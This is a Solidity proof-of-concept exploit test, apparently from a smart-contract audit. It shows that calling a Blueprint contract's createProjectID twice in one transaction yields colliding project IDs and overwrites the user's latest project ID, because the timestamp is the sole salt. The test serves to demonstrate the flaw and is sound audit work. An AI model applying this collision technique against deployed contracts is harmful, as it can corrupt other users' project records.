// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IBlueprintCreateProject_185_L10_r1 {
    function createProjectID() external returns (bytes32);
    function getLatestUserProjectID(address addr) external view returns (bytes32);
}

contract SameTxCreateProjectCaller_185_L10_r1 {
    function callTwice(address bp)
        external
        returns (bytes32 firstId, bool secondOk, bytes32 secondId, bytes32 latestAfterFirst, bytes32 latestAfterSecond)
    {
        firstId = IBlueprintCreateProject_185_L10_r1(bp).createProjectID();
        latestAfterFirst = IBlueprintCreateProject_185_L10_r1(bp).getLatestUserProjectID(address(this));

        (secondOk, bytes memory ret) =
            bp.call(abi.encodeWithSelector(IBlueprintCreateProject_185_L10_r1.createProjectID.selector));
        if (secondOk && ret.length >= 32) {
            secondId = abi.decode(ret, (bytes32));
        }

        latestAfterSecond = IBlueprintCreateProject_185_L10_r1(bp).getLatestUserProjectID(address(this));
    }
}

contract Exploit_185_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        SameTxCreateProjectCaller_185_L10_r1 caller = new SameTxCreateProjectCaller_185_L10_r1();
        _attacker(address(caller));

        (bytes32 firstId, bool secondOk, bytes32 secondId, bytes32 latestAfterFirst, bytes32 latestAfterSecond) =
            caller.callTwice(address(blueprint));

        // If timestamp is the sole salt, both same-transaction calls collide.
        // The second call must succeed and overwrite the latest project ID for the collision to be real.
        assertTrue(secondOk, "second createProjectID reverted; no same-block overwrite");
        assertEq(firstId, secondId, "project IDs differ; timestamp is not the sole salt");
        assertEq(latestAfterFirst, firstId, "first latest project ID mismatch");
        assertEq(latestAfterSecond, secondId, "latest project ID was not overwritten");
    }
}
